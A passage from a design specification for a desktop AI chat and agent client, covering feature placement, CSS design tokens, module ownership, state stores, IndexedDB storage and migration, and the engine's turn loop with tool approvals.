  ┌───────────────────────────────────────────────┐
  │ ◇ GPT-5 ▾                              ⤢  ✕   │
  │ Ask anything…                                 │
  │───────────────────────────────────────────────│
  │ (streamed answer, Markdown)                   │
  │                                   Open in app │
  └───────────────────────────────────────────────┘
  ```
  Enter creates a Chat-mode conversation in the main window (not activated), streams the answer back. "Open in app" activates it in the main window and hides the quick window.
- **Computer-use explainer** dialog (first enable; ux-audit §4.10) with "Don't show again" (`settings.computer.explainerSeen`).

### 2.17 Remote control UI

Desktop: remote-control.md §10 (RemoteBadge in the title-bar slot `remote-badge`, PairDialog, Settings ▸ Remote control). Phone client: remote-control.md §8 with these deltas: conversation mode chip uses `mode` (Chat/Workspace); permission options include **Plan** (never Full access unless `allowEscalation`); the New sheet offers assistant selection by name when assistants exist; sidebar-like list shows status glyphs equivalent to §2.3; the main screen groups "Needs you / Running / Recent" like the Agents sheet. Desktop dialog for a known device reconnecting from a new IP (§4.9): "Pixel 8 reconnected from a new address (192.168.1.23) · Allow · Revoke".

### 2.18 Where every feature lives

| Feature | Location |
|---|---|
| Model choice | Composer model chip (Ctrl+M), full picker (Ctrl+Shift+M), palette `m:` |
| Default models | Settings ▸ Models; picker "Set as default" |
| Favorites | ★ in picker; top of model popover; Settings ▸ Models |
| System prompt | Tune ▸ Instructions; empty-state "Instructions" chip; chat ⋯ ▸ Edit instructions…; shared instructions in Assistant / Project / Workspace settings |
| Assistants (ex-Presets) | Library ▸ Assistants; + menu ▸ Assistant; empty-state chip; palette; Tune header |
| Running agents across chats | Agents sheet (Ctrl+Shift+A, ⧉ in the sidebar); title-bar needs-you pill; mode-switch badges |
| Find in this chat | Ctrl+F find bar |
| Tags | chat ⋯ ▸ Tags…; sidebar filter menu; palette `tag:` |
| Incognito | New ▾ ▸ New incognito chat; palette |
| Params, endpoints, extra body, request preview | Tune ▸ Basics / Providers / Advanced / Raw |
| Thinking effort | Composer Think chip; Tune ▸ Basics |
| Web search | + menu toggle → token; Tune ▸ Basics |
| Temperature | Tune ▸ Basics only |
| Role insert / prefill / generate from history | Composer `⋯` (Developer mode); "Continue" in last-message ⋯ and the attention bar |
| Folder open/switch | Sidebar Workspace view New ▾; Ctrl+O; palette; chat ⋯ ▸ Move to workspace |
| Permission mode | Composer chip (Shift+Tab); Settings ▸ Agent; Workspace settings |
| MCP | + menu ▸ Connectors; Settings ▸ Connectors |
| Computer use | + menu ▸ Use my computer; Settings ▸ Computer use |
| File tree | Inspector ▸ Files |
| Plan / todos | Inspector ▸ Plan; attention-bar plan chip |
| Diffs / undo / rewind | Tool rows; Inspector ▸ Changes; message ⋯ ▸ Rewind to here |
| Background commands, terminals | Inspector ▸ Terminal |
| Stats / cost | Message footer; title-bar usage popover; Settings ▸ Usage |
| Logprobs, raw request | Message ⋯ |
| Export chat | Chat ⋯ ▸ Export; palette |
| Export/import all, delete all | Settings ▸ Data & storage |
| Keys, balance | Settings ▸ Providers; sidebar account chip |
| Theme | Settings ▸ Appearance; palette "Toggle theme" |
| Slash commands | Composer `/`; all are palette commands |
| Compact | `/compact`; usage popover; attention bar ≥ 85 % |
| Shortcuts | Settings ▸ Keyboard; Ctrl+/ |
| Remote control | Settings ▸ Remote control; title-bar badge; tray; palette |
| Providers | Settings ▸ Providers; picker facets |
| Projects | Sidebar Chat view ▸ Projects; Library ▸ Projects; breadcrumb; chat ⋯ ▸ Move to project |
| Prompt library | Composer `/` and + menu; palette `!`; Library ▸ Prompts |
| Memory (S) | Library ▸ Memory; "Remembered" notice rows |
| Artifacts | Message artifact cards; Inspector ▸ Artifacts (auto-opens on the first artifact); palette "Artifacts…" |
| Context breakdown | Inspector ▸ Info ▸ Context; usage popover "Open Info" |
| Search | Ctrl+K (titles), `>` or Ctrl+Shift+F (messages), Ctrl+F (this chat) |
| Usage & budget | Settings ▸ Usage; attention-bar budget item |
| Updates | Settings ▸ About; update banner in the sidebar footer |

### 2.19 Wireframes

Normative: ux-audit §4.1 (onboarding step 2), §4.2 (chat empty), §4.3 (chat with Tune), §4.4 (workspace with approval and Changes), §4.5 (workspace empty), §4.6 (model popover), §4.7 (palette), §4.8 (settings), §4.9 (remote), §4.10 (computer explainer), plus §2.1, §2.3, §2.6, §2.7, §2.8 and §2.16 here. Where ux-audit shows the permission chip without Plan, add Plan. Where it says "Profiles", read "Assistants".

### 2.20 Design tokens (`src/styles/tokens.css`, owned by P02)

The token set is **ux-audit §3.1 verbatim** (scale knobs, type, spacing, control heights, radii, layout, motion, z-index, light and dark palettes, density, reduced motion), plus these additions, which P02 must include:

```css
:root {
  --sidebar-min: 200px; --sidebar-max: 360px; --rail-w: 48px;
  --inspector-min: 320px; --inspector-max: 560px;
  --content-min: 520px; --settings-nav-w: 220px;
  --sheet-w: 420px; --palette-w: 640px; --picker-w: 960px;
  --composer-max-h: 40vh;
  --scrollbar: rgba(127, 127, 127, 0.35);
  --status-running: var(--text-2); --status-needs: var(--warn); --status-unread: var(--info); --status-error: var(--danger);
  --perm-auto: var(--info); --perm-full: var(--danger);
  /* filled accent surfaces (primary buttons, selected chips, badges with text) use --accent-solid + --on-accent;
     --accent itself is for rules, rings, icons and text on neutral backgrounds */
  --on-accent: #ffffff;
}
/* --accent-solid values are chosen so white text is ≥ 4.5:1; --accent (text/icon use) is ≥ 4.5:1 on --bg-app in dark,
   and the light theme overrides --accent with the darker *-solid value so accent text stays ≥ 4.5:1 on white */
:root[data-accent="indigo"] { --accent-solid: #4f46e5; }
:root[data-accent="blue"]   { --accent: #3b82f6; --accent-hover: #2f6fe0; --accent-soft: rgba(59,130,246,.12); --accent-border: rgba(59,130,246,.40); --accent-solid: #2563eb; }
:root[data-accent="teal"]   { --accent: #14b8a6; --accent-hover: #0fa392; --accent-soft: rgba(20,184,166,.12); --accent-border: rgba(20,184,166,.40); --accent-solid: #0f766e; }
:root[data-accent="orange"] { --accent: #e8772e; --accent-hover: #d46a24; --accent-soft: rgba(232,119,46,.12); --accent-border: rgba(232,119,46,.40); --accent-solid: #c2410c; }
:root[data-accent="pink"]   { --accent: #e0529c; --accent-hover: #cc468c; --accent-soft: rgba(224,82,156,.12); --accent-border: rgba(224,82,156,.40); --accent-solid: #be185d; }
:root[data-theme="light"] { --accent: var(--accent-solid); }
/* indigo = defaults from ux-audit §3.1 plus --accent-solid above. --focus-ring is defined as: 0 0 0 2px var(--bg-app), 0 0 0 4px var(--accent-border) */
:root[data-motion="reduce"] *, :root[data-motion="reduce"] *::before, :root[data-motion="reduce"] *::after {
  animation-duration: 1ms !important; transition-duration: 1ms !important;
}
```

`applyAppearance(settings)` (P02) sets `data-theme` (`light`/`dark`; `system` resolved with `matchMedia('(prefers-color-scheme: dark)')` plus a change listener), `data-accent`, `data-density`, `data-motion` (`reduce` when the setting is `on`, or `system` and the media query matches), `--font-scale`, and overrides `--font-mono` when `codeFont` is set. P99 calls it before first render and whenever appearance settings change.

`src/styles/base.css` (P02): reset; `html, body, #root` full height; body `--font-sans`, `--fs-sm`, `--lh-ui`, `--bg-app`, `--text-1`; thin scrollbars; `:focus-visible { outline: none; box-shadow: var(--focus-ring) }`; selection colour; `.sr-only`; `kbd`; `[data-tauri-drag-region] { user-select: none }`.

### 2.21 Component and CSS conventions

- **Class prefixes**: `ui-` P02, `sh-` P09, `ch-` P10 chat, `md-` P10 markdown, `ar-` P10 artifacts, `cp-` P11 composer, `mp-` P11 model picker, `st-` P12 settings, `ob-` P12 onboarding, `ws-` P13, `lb-` P14, `tn-` P15, `rm-` P16, `qk-` P07. No styling of bare elements outside `base.css`.
- **Sizes**: controls `--h-*`, paddings `--sp-*`, radii `--r-*`, font sizes `--fs-*`; at most 3 font sizes per component.
- **Buttons**: one primary per view; primary = `--accent-solid` background with `--on-accent` text. Composer chips are ghost, `--r-full`, `--h-sm`. Risk colours only on the permission chip and danger actions.
- **Status is never colour-only**: needs-you `◆`, unread `●`, running spinner `◐`, error `!`, ok `✓` (P02 `StatusDot` draws distinct shapes, plus `aria-label`).
- **Icons**: 16 px in chrome, 14 px in chips and rows, 1.5 px stroke, `currentColor`, only from `src/ui/icons.tsx`.
- **Accessibility**: real `<button>`/`<a>`/`<input>` or `role` + `tabIndex` + key handling. Lists use roving tabindex (`useRovingFocus`). Live regions: toasts `aria-live="polite"`, streaming message throttled.
- **Layers**: every menu, popover, dialog, sheet, palette and lightbox goes through P02 `Layer` (portal + layer stack) so the Esc rule and focus return work everywhere.
- **Motion**: per ux-audit §3.4; only transform/opacity animate; never animate the height of streaming content.
- **Copy**: sentence case; no trailing period on buttons; "Ctrl" spelled out; numbers via `toLocaleString()`.
- **Empty/error states**: P02 `EmptyState` and `InlineError`.
- **Performance hygiene**: narrow selectors; lists > 150 rows use `VirtualList`; heavy panes and pages are `React.lazy`.

---

## 3. Architecture

### 3.1 Target layout and ownership map

```
quick.html, package.json, package-lock.json, vite.config.ts, vitest.config.ts, tsconfig.json, tsconfig.test.json   P00
scripts/check-bundle.mjs                                                                 P00
index.html                                                                               P99
src/
  main.tsx, App.tsx, bootstrap.ts, app.css, Recovery.tsx       P99  (App.tsx < 200 lines)
  core/types.ts, core/engine.ts, state/createStore.ts         P00  (frozen, verbatim §4.1, §4.2, §4.3)
  core/{tauri,rust,format,tree,diff,toolinfo,templates}.ts    P01  (uid lives in format.ts; rust.ts = typed wrappers + TS mirrors of Rust types, §4.8)
  state/{stores,stream,actions,ui,library,selectors,hooks}.ts P01
  storage/{db,repo,persistQueue,blobs,migrate,settings,export,debug,fixtures}.ts  P01  (settings.ts must not import db.ts: the quick window imports it)
  search/{index.ts,search.worker.ts,knowledge.ts}             P01
  ui/**  (primitives, icons, hooks, registry/*, VirtualList, fuzzy, appearance, ui.css)   P02
  styles/{tokens.css,base.css}                                P02
  providers/types.ts                                          P00  (frozen, verbatim §4.4)
  providers/{index,registry,transport,keys,canonical,toolschema,reasoning,catalog,pricing,run,hooks,curated}.ts  P03
  providers/defs/*.ts, providers/dialects/openai-chat.ts      P03
  providers/dialects/{anthropic,openai-responses,gemini}.ts   P17
  providers/__fixtures__/openai-chat/**                       P03
  providers/__fixtures__/{anthropic,openai-responses,gemini}/**   P17
  params/{schema,state,support}.ts                            P03
  engine/**                                                   P08
  shell/**                                                    P09
  chat/**  (incl. chat/markdown/**, chat/artifacts/**)        P10
  composer/**  (incl. composer/models/** model picker)        P11
  settings/**, onboarding/**                                  P12
  workspace/**  (inspector panes Files/Changes/Plan/Terminal)  P13
  library/**  (incl. LibraryPage)                             P14
  tune/**  (Tune pane, Info pane incl. Context section)      P15
  remote/**                                                   P16
  desktop/**, quick/**                                        P07
  (legacy) App.tsx main.tsx types.ts store.ts api.ts agent.ts mcp.ts computer.ts params.ts utils.ts styles.css hljs.css components/**   P99 deletes
src-tauri/
  Cargo.toml, Cargo.lock                                      P00
  tauri.conf.json, capabilities/*.json, permissions/**, build.rs, src/lib.rs, src/main.rs   P99
  src/{tools.rs,tools/file_index.rs,procs.rs,docs.rs,computer.rs,tests.rs}   P05
  src/workspace/{mod,git,pty,preview,tests}.rs, tests/workspace_harness.rs   P05
  src/mcp.rs                                                  P04
  src/net/{mod,framer,secrets,tests}.rs, tests/net_harness.rs P04
  src/remote/{mod,hub,http,ws,auth,netif,testing,tests}.rs, tests/remote_harness.rs, examples/remote_mock.rs, remote/{index.html,icon.svg}   P06
  src/desktop/{mod,tray,quick,attention,artifacts,updater,tests}.rs, tests/desktop_harness.rs, icons/{tray.png,attention.png}   P07
```

### 3.2 State management

No state library. P01 ships a ~60-line external store (`createStore`) consumed with `useSyncExternalStore` and selectors (§4.2). State is split so a streaming token wakes exactly one component:

| Store | Contents | Persisted | Main writers | Main readers |
|---|---|---|---|---|
| `settingsStore` | `Settings` | localStorage `routerchat.settings.v2` (debounced 300 ms) | settings UI, engine (recentModels) | everyone (narrow selectors) |
| `convStore` | `byId: Record<id, Conversation>` (metas only), `loaded` | IDB `convs` via PersistQueue | actions | sidebar, title bar, palette |
| `msgStore` | per conversation: `byId` messages, `status` | IDB `messages` | actions (engine) | chat view (per message selectors) |
| `streamStore` | live buffers for pending messages (mutable, versioned, frame-coalesced notify; see flush rule below) | no (snapshots every 2 s into `msgStore` via actions) | engine | the one streaming message, remote tap |
| `runStore` | `runs: Record<convId, RunState>`, `approvals: Record<callId, PendingApproval>`, `queued: Record<convId, QueuedInput[]>` | no | engine | sidebar glyphs, attention bar, Agents sheet, remote, desktop |
| `uiStore` | view mode, active id, panels, page, palette, overlays, selection, update banner, desktop status | `kv` (layout parts only) | UI actions in `src/state/ui.ts` (§4.2) | shell, everyone |
| `catalogStore` | `CatalogState` (models, byRef, families, provider status, accounts, endpoints cache) | `kv` (SWR) | providers | picker, Tune, composer, settings |
| `mcpStore` | `states: Record<serverId, McpServerState>` | no | engine (MCP manager) | composer + menu, settings, Info ▸ Context |
| `libraryStore` | projects, assistants, prompts, memory | IDB stores | library actions | composer, sidebar, settings, engine |
| `artifactStore` | `byId: Record<id, Artifact>`, `byConv` index | IDB `artifacts` | engine, chat view | artifacts pane, palette |

Rules:
- Mutations only through `src/state/actions.ts`, `src/state/ui.ts` and `src/state/library.ts`, never `store.set` from components or other packages (the engine included; P08 uses the same actions plus the engine-only run actions in §4.2). Actions update the store immutably and enqueue persistence.
- Components select the smallest slice: e.g. `useStore(convStore, s => s.byId[id]?.title)`. Every hook that returns an array or object (`useApprovals`, `usePath`, `useQueued`, sidebar selectors) returns a reference that is stable until its contents change (memoized or `shallowEqual`-compared), so callers never re-render on unrelated store changes.
- Derived values (sidebar groups, active path, sibling info) are memoized selectors in `src/state/selectors.ts`; their hook forms live in `src/state/hooks.ts`.
- Non-UI code contains no JSX or hooks (§0.1 rule 10).
- **Streaming flush rule.** `streamStore` coalesces notifications to one per animation frame **while `document.visibilityState === "visible"`**. When the document is hidden (minimized, tray, quick-ask-from-tray, computer use with the window minimized), rAF does not run, so it flushes through a `MessageChannel` macrotask instead (at most one pending flush; switches automatically on `visibilitychange`). `onAny` listeners are called once per flush in both cases. Timers are never used on the streaming path. The 2 s `msgStore` snapshot uses the same flush hook (checks elapsed time on each flush) plus the final write on completion, so throttled timers can't stall it.

### 3.3 Storage (IndexedDB v2) and migration

Normative design: performance.md §2 (goals, blob refs, write path, read path, debug data, GC, migration, search), with these v1 deltas:

**Database** `routerchat`, IDB version 1. Object stores:

| Store | keyPath | Indexes | Contents |
|---|---|---|---|
| `meta` | `key` | — | `{key:"schema", version:2, migrating?, migrationAttempts?, migrationSkipped?, migratedFromV1At?, legacyDeleteAfter?}`; `{key:"migrated", ids: Record<legacyConvId, {newId, messages}>}`; `{key:"legacyBackup", path?}` |
| `convs` | `id` | `updatedAt` | `Conversation` (no messages) |
| `messages` | `id` | `byConv` → `[convId, seq]` | `ChatMessage` (binary fields hold BlobRefs) |
| `blobs` | `hash` | — | `{hash, mime, size, data: Blob, width?, height?, thumbHash?, gzip?: boolean, createdAt}` |
| `debug` | `msgId` | `createdAt` | `{msgId, convId, createdAt, full: boolean, request, response?}`: the newest 200 records / 25 MB are full; older ones are **downgraded** to summary records (`full:false`: url, provider, model, canonical params, tool names, message count, response metadata without content) instead of being deleted; summaries are capped at 20,000 records |
| `kv` | `key` | — | catalog caches, drafts (`draft:<convId>`), layout, onboarding progress, search-index meta |
| `projects` | `id` | — | `Project` |
| `assistants` | `id` | — | `Assistant` (built-ins are code, not stored, unless edited) |
| `prompts` | `id` | — | `PromptTemplate` |
| `memory` | `id` | — | `MemoryItem` |
| `knowledge` | `id` | `byProject` → `projectId` | `KnowledgeChunk` |
| `artifacts` | `id` | `byConv` → `convId` | `Artifact` |
| `usage` | `key` | `byDay` → `day` | `UsageRow` (key = `${day}|${ref}|${projectId ?? ""}`) |

**Message tree.** Messages carry `parentId`; `Conversation.currentLeafId` selects the visible path (walk parents from the leaf). `seq` is insertion order per conversation (monotonic, from `nextSeq`); siblings order by `seq`. Operations (implemented as pure helpers in `src/core/tree.ts` and actions):
- Append: `parentId = currentLeafId`, then leaf = new message.
- Regenerate assistant message M: new assistant message with `parentId = M.parentId`; leaf = new.
- Edit-and-resend user message U: new user message with `parentId = U.parentId`; generation continues from it.
- Edit without resend: patch in place.
- Select sibling: leaf = deepest descendant of the chosen sibling following the highest-`seq` child at each step.
- Delete message M: children re-parented to `M.parentId`; if M was the leaf, leaf = `M.parentId`. Undo restores M and the old parent links.
- Compact: summary message (`role:"user", summary:true`) as a **new root** (`parentId:null`); leaf = summary. The old branch stays reachable through the root-level version pager ("Before compaction").
- Clear (`/clear`): deletes all messages of the conversation (Undo toast keeps them in memory for 10 s).
- Branch to new chat: copies the path up to M into a new conversation (new ids, same structure).
- Loading: opening a conversation loads **all** its message rows with `byConv` (`getAll` over the key range). Binary data and debug copies are out of row, so 1,000 messages is ~1–3 MB and loads in < 60 ms. The last 5 opened conversations stay in memory (LRU); others are evicted from `msgStore`. **Never evicted** (pinned regardless of LRU position): conversations that are running, waiting for approval, have queued input, are remote-subscribed (P16 calls `pinMessages(convId, "remote", true)`), or are open in quick ask (P07 pins with reason `"quick"`).
- Empty check: "is this conversation empty" is always `conv.messageCount === 0` (the denormalised count), never `getPath().length === 0` (which is `[]` while messages load).

**Write path.** `PersistQueue` (performance.md §2.4): dirty metas/messages/deletes batched into one readwrite transaction per flush via `requestIdleCallback` (timeout 1 s). Streaming messages are snapshotted at most every 2 s and written immediately on completion, error or stop. Urgent flush (`flushPersistence()`) on `visibilitychange → hidden`, `pagehide`, before quit (§3.12), before installing an update, before export and before migration. There is **no** JS `onCloseRequested` handler (§3.12).

**Interrupted runs.** On bootstrap, any message row with `pending: true` (the app quit or crashed mid-turn) is patched to `pending:false, error:"Interrupted when RouterChat closed.", errorCode:"interrupted"` keeping its partial content; the conversation gets `lastError`. Background commands still running at quit are recorded by the engine in `kv` key `interrupted` (`string[]` of command lines) from its `onBeforeQuit` hook (§3.12; best effort — a crash records nothing); Rust then terminates them (`procs::shutdown()`, §3.7). Bootstrap shows them once as the "Interrupted" attention item and deletes the key.

**Persistence protection.** `bootstrapState()` calls `navigator.storage.persist()` once (and `navigator.storage.persisted()` on every start); the state is shown in Settings ▸ Data with a "Request protection" button. The origin must stay `http://tauri.localhost` (never change `identifier` or `useHttpsScheme`); P99 asserts `location.origin` in a smoke test.

**Incognito.** Incognito conversations never enter the PersistQueue; their blobs are kept in an in-memory map (`ingestDataUrl` checks the conversation's `incognito` flag via `opts.memoryOnly`), no debug records are written, memory tools are not offered, and they vanish on restart. Usage rows are still recorded (they carry no conversation or content).

**Blobs.** All `data:` URLs entering the app (attachments, pasted images, generated images, tool images, screenshots, MCP images) are ingested by `ingestDataUrl` → SHA-256 → `blobs` (deduplicated) → `rcblob:<hash>` stored in the message. Images > 300 KB get a 320 px JPEG thumb. Undo snapshots (`toolMeta.previous/after` from Rust) are gzip-compressed (`CompressionStream`) into blobs and replaced by `previousRef/afterRef` plus precomputed `hunks` (≤ 600 lines). Display uses `useBlobUrl(ref)` (LRU of 200 object URLs). Request building uses `resolveBlobForApi(ref)` (LRU of 12 data URLs). Screenshot retention: computer screenshots older than the newest `settings.computer.keepFullScreenshots` (default 20) per conversation are replaced by their thumb. GC runs once per launch 30 s after start (mark from `messages` + `artifacts` + `knowledge`, sweep unreferenced blobs older than 1 h).

**Debug data.** Messages store only `hasDebug`. Full redacted requests/responses go to the `debug` store and a 20-entry in-memory ring; past the cap, records are downgraded to summaries, not deleted (table above). "View raw request" shows the full record when present, else the summary with the note "Full request body kept only for recent messages".

**Settings** stay in localStorage (small, needed synchronously before first paint): key `routerchat.settings.v2`. The v1 key is left untouched as a backup.

**Migration from v0.3** (performance.md §2.7, idempotent, batched 10 conversations per transaction, newest first, progress view if > 300 ms) plus:
0. **Robustness.** `meta.migrationAttempts` is incremented before each run; after 2 failed runs bootstrap stops auto-retrying and shows the "Upgrade paused" screen (§2.15b). Each conversation and each message is converted inside its own try/catch: a message whose ingest fails (malformed data URL, decode error) keeps its raw value inline and gets a `notice` row "Some attachments couldn't be upgraded"; a conversation that fails entirely is skipped and listed in the What's new card. References are released as batches complete (`legacy[i] = null`) so peak memory stays ≈ one copy. **Ids**: messages with a missing id get `uid()`; a message id already present in the `messages` store (or earlier in this run) is re-id'd and its `parentId`/`toolCallId` references inside the conversation are rewritten. The same normalisation runs for imports. `meta.migrated` records every legacy conversation id → new id with its message count as it is written.
1. Tree: each legacy conversation's messages become a linear chain (`parentId` = previous message id, first = null), `seq` = index, `currentLeafId` = last id.
2. `turnId`: each user message starts a turn; following assistant/tool messages get `turnId = <that user message id>`.
3. Mode/tools: `workspace` → `mode:"workspace"`; else `mode:"chat"`. `tools = { web: params.enabled["plugin.web"] === true, connectors: (!mcpOff && legacySettings.mcpServers.some(s => s.enabled)) ? "all" : [], computer: !!computerUse }`. Then `params.enabled["plugin.web"]` is set false (web is now `tools.web`).
4. Model refs: bare ids become `openrouter:<id>`.
5. Denormalized fields computed: `messageCount`, `nextSeq`, `preview`, `totalCost`, `totalTokens`, `lastContextTokens`, `titleSource` (`"auto"` unless title is "New chat").
6. Settings v1 → v2 (table below), presets → assistants, recent folders → workspaces.
7. **Always-allow keys.** Legacy `alwaysAllow` entries are tool names. They are kept as-is: in v1 the exact key `"run_command"` (no `:prefix`) means "all commands" (v0.3 semantics); v1 itself only creates `run_command:<first word>` keys. Other tool names keep their meaning. Covered by the mapping test.
8. **Debug data**: full debug records are kept for the newest 20 assistant messages; older legacy debug data becomes summary records (not dropped).
9. **Legacy key deletion.** Before the legacy key is ever deleted: (a) every legacy conversation id must be present in `meta.migrated` with a matching message count and its new conversation must exist; (b) a one-time JSON backup of the raw legacy value has been written to `<app data>\backups\v0.3-conversations-<date>.json` through `backup_write` (§3.8; path stored in `meta.legacyBackup`); (c) at least 14 days have passed (`legacyDeleteAfter`) and `migrationSkipped` is not set. If any check fails the key is kept. Count comparison alone is never used.
10. **Developer mode** is turned on for migrated profiles (existing users had role insert, prefill and generate-from-history in the main UI), and the What's new card lists where features moved: temperature → Tune ▸ Basics; role insert / prefill / generate from history → composer ⋯ (Developer mode); presets → Library ▸ Assistants; MCP → + menu ▸ Connectors; parameters panel → Tune.

**Web-search defaults.** `plugin.web` leaves params. `settings.defaultParams.enabled["plugin.web"] === true` becomes `settings.defaultTools.web = true` (new chats start with Web on); presets with it become `Assistant.tools.web = true`; the `plugin.web` flag is then removed from those param states (engine/search sub-options stay).

| v1 setting | v2 |
|---|---|
| `apiKey` | moved to Credential Manager by P03 `migrateLegacyKey()` (then blanked in v1 copy) |
| `theme` | `theme` (same values) |
| `defaultModel` | `defaultModels.chat` and `.workspace` = `openrouter:<id>` |
| `defaultSystemPrompt`, `defaultParams` | same (`plugin.web` → `defaultTools.web`, see below) |
| `presets[]` | `Assistant` rows (emoji "🤖", instructions = systemPrompt, model, params) |
| `favorites` | `openrouter:`-prefixed |
| `referer`, `appTitle`, `extraHeaders` | OpenRouter `ProviderConfig.headers` (`HTTP-Referer`, `X-Title`, parsed extras) |
| `sendOnEnter`, `autoTitle`, `showStats` (bool) | same; `showStats` → `"hover"` / `"never"` |
| `fontSize` (px) | `fontScale = fontSize / 15` clamped 0.875–1.25 |
| `recentFolders` | `workspaces` (`{path, name: folderName, lastUsedAt: now - index}`) |
| `defaultAgentMode`, `maxAgentSteps`, `agentInstructions`, `loadProjectInstructions`, `attachMentions` | same |
| `mcpServers[].autoApprove` | `approval: autoApprove ? "all-free" : "ask"` |
| `computerHideWindow`, `computerMaxWidth`, `computerKeepScreens`, `computerSettleMs` | `computer.{hideWindow,maxWidth,keepScreens,settleMs}` |
| (new) | defaults per `DEFAULT_SETTINGS` (§4.1) |

`onboardingDone` = true when a v1 settings object with an `apiKey` existed (existing users skip onboarding and see "What's new" instead). `developerMode` = true for every migrated profile (item 10). `desktop.quickAskHotkey` = `null` (What's new offers to enable it).

**Search.** Title/preview search is synchronous over `convStore` metas with `useDeferredValue`. Message search runs in `search.worker.ts`: opens the same DB, cursors over `messages` (newest first by iterating conversations by `updatedAt`), case-insensitive substring and all-words matching, streams hits (`SearchHit`) back in batches of 20, cancellable per query. Knowledge retrieval (`retrieveKnowledge`) is BM25 over a project's chunks (computed in the main thread; projects are small) with a token budget.

**Export/import.** Two formats, streamed into a `Blob` from parts:
- **Full backup** (`exportAll()`, default in Settings ▸ Data): `{ format: "routerchat-backup", version: 2, exportedAt, conversations: [{...Conversation, messages: ChatMessage[] /* full tree rows */}], projects, assistants (non-built-in), prompts, memory, knowledge: KnowledgeChunk[], artifacts, usage: UsageRow[], settings }` with blobs re-inlined as data URLs. `settings` is the v2 object with **secrets stripped**: no keys (never there), MCP `env` values replaced by `"<redacted>"`, MCP/provider `headers` values replaced by `"<redacted>"` (names kept), `remote` device data not included.
- **Compatible** (`exportAll({compatible: true})`): the v0.3 shape (linear current path per conversation, `version: 1`), for older tools; branches and library data are lost (the UI says so).
Import accepts v0.3 (`version: 1`, linear), and v2 backups; detection by `format`/`version`. All messages run through the migration normalisation (ids, tree, blobs). Imported conversations get new ids if their id exists already; library items with an existing id are skipped unless "Replace" is chosen. HTML export: self-contained document with inline CSS (tokens + markdown + highlight theme) and pre-rendered Markdown HTML.

### 3.4 Engine

The engine (`src/engine/`, P08) is plain TypeScript that drives the stores. It is the only code that calls models or tools. UI, remote, quick ask and slash commands use only `EngineApi` (§4.3). P99 calls `setEngine(createEngine({ providers }))` in bootstrap.

**Modules**
| File | Responsibility |
|---|---|
| `index.ts` | `createEngine(deps): EngineApi` (§4.3 `EngineDeps`: `providers`, `call`, `now`, injectable for tests); event bus; wiring; registers an `onBeforeQuit` hook (records running background commands) |
| `queue.ts` | follow-up queue per conversation (`whenBusy: "queue"`): stored in `runStore.queued`; after `turn:end` with status `ok` the next queued input is sent; on `error`/`stopped` the queue is kept and shown (user decides) |
| `context.ts` | `contextBreakdown(convId)`: the system prompt parts in assembly order with source labels and token estimates, tool schema tokens, message tokens (used by Info ▸ Context and Tune's inherited list) |
| `turn.ts` | `runTurn` loop and `generateOnce` (port of App.tsx 381–636) using `providers.runModel`; streaming via `streamStore`; finalisation, usage recording, title generation trigger |
| `request.ts` | builds `ChatRequest`: model resolution, system prompt assembly, tool set, history path pruning (screenshots), blob resolution |
| `system.ts` | system prompt assembly (order below) |
| `tools/local.ts` | port of `agent.ts` TOOL_DEFS, `executeTool`, `needsApproval`, prompts; `propose_plan`, `create_artifact`, `todo_write` |
| `tools/mcp.ts` | port of `mcp.ts` + the MCP connection manager from App.tsx 241–310 (connect, reconnect, status polling every 5 s, tool-list refresh) writing `mcpStore` |
| `tools/computer.ts` | port of `computer.ts` + hide/show window logic |
| `tools/memory.ts` (S), `tools/task.ts` (S) | memory tools; subagent `task` tool |
| `approvals.ts` | approval queue, `decide`, always-allow, `commandAllow` prefixes, previews for `PendingApproval` |
| `changes.ts` | undo per change, undo turn, rewind (code/chat/both), snapshot ingestion |
| `compact.ts` | compaction (summary as new root), "Compact and retry" |
| `slash.ts` | registers engine slash commands in the command registry; `runSlash` |
| `titles.ts` | auto titles via `runUtility` |
| `mentions.ts` | @mention attachment (port of App.tsx 858–875) |
| `budget.ts` | daily/monthly spend check before each model call |
| `usage.ts` | `recordUsage` on completion |
| `quick.ts` | helper used by P07: `askQuick(text, model?)` → creates a non-activated chat and returns its id |

**Turn algorithm** (keeps v0.3 semantics):
1. `send(convId, input, opts)`: if a run exists: `whenBusy` `"reject"` (default) → `EngineError("busy")`; `"queue"` → append to `runStore.queued[convId]` and resolve `{queued: true}`; `"interrupt"` → `stop(convId)`, await the run's end, then continue. Reject `no_key` if the model's provider reports no key (`providerHasKey === false`; `null` = unknown → try). Workspace mode: reject `EngineError("unavailable", "Folder not found")` when `paths_exist([workspace])` is false. Ingest attachments to blobs (memory-only for incognito); @mentions (Workspace, `attachMentions`); append the user message (`via` stamped); trigger title generation when `titleSource === "default"`; start `runTurn`.
2. `runTurn`: create `turnId`, `RunState{status:"running"}`, emit `turn:start`. **Connectors**: if the harness is on and a selected MCP server is still `connecting`, set `activity` "Connectors starting…" and wait up to 10 s (or until `skipConnectorWait(convId)`) before the first generation; servers still not connected are left out for this turn with a notice row. Loop up to `maxSteps` (1 if the harness is off): budget check → `generateOnce` → if tool calls and all are agent tools, run each via `runToolCall` sequentially (approvals may set status `waiting`) → repeat. User-defined tools pause the loop (custom tool reply). On step limit: status `paused`, `pausedReason:"max-steps"`, attention item "Continue".
3. `generateOnce`: append pending assistant message (`turnId`, `parentId` = leaf), `streamStore.begin`, call `runModel` with `onDelta` → `streamStore.push` (and emit `delta` event with offsets for remote and quick ask), `onStatus` → `streamStore.status` (the provider layer reports retries, e.g. "Rate limited · retrying in 12s"), snapshot to `msgStore` every 2 s (flush-hook based, §3.2); on end, finalize message (stats incl. `providerId`, `costEstimated`), save debug (not for incognito), record usage, emit `message:done`. Generated images given as `https:` URLs are fetched through `net_fetch` (`responseType:"base64"`) and ingested as blobs at completion (CSP blocks direct loads).
4. Errors: `ProviderError` → message `error` + `errorCode` (codes in §2.4); an error after ≥ 1 delta keeps the partial content and uses `errorCode: "stream_dropped"` (Continue/Retry); `context_length` offers "Compact and retry"; abort → "Stopped".
5. Harness active iff `mode === "workspace"` or `tools.computer` or `tools.connectors` resolves to ≥ 1 server that is **configured and enabled** in `settings.mcpServers` (connection state does not matter; see the connectors wait in step 2).

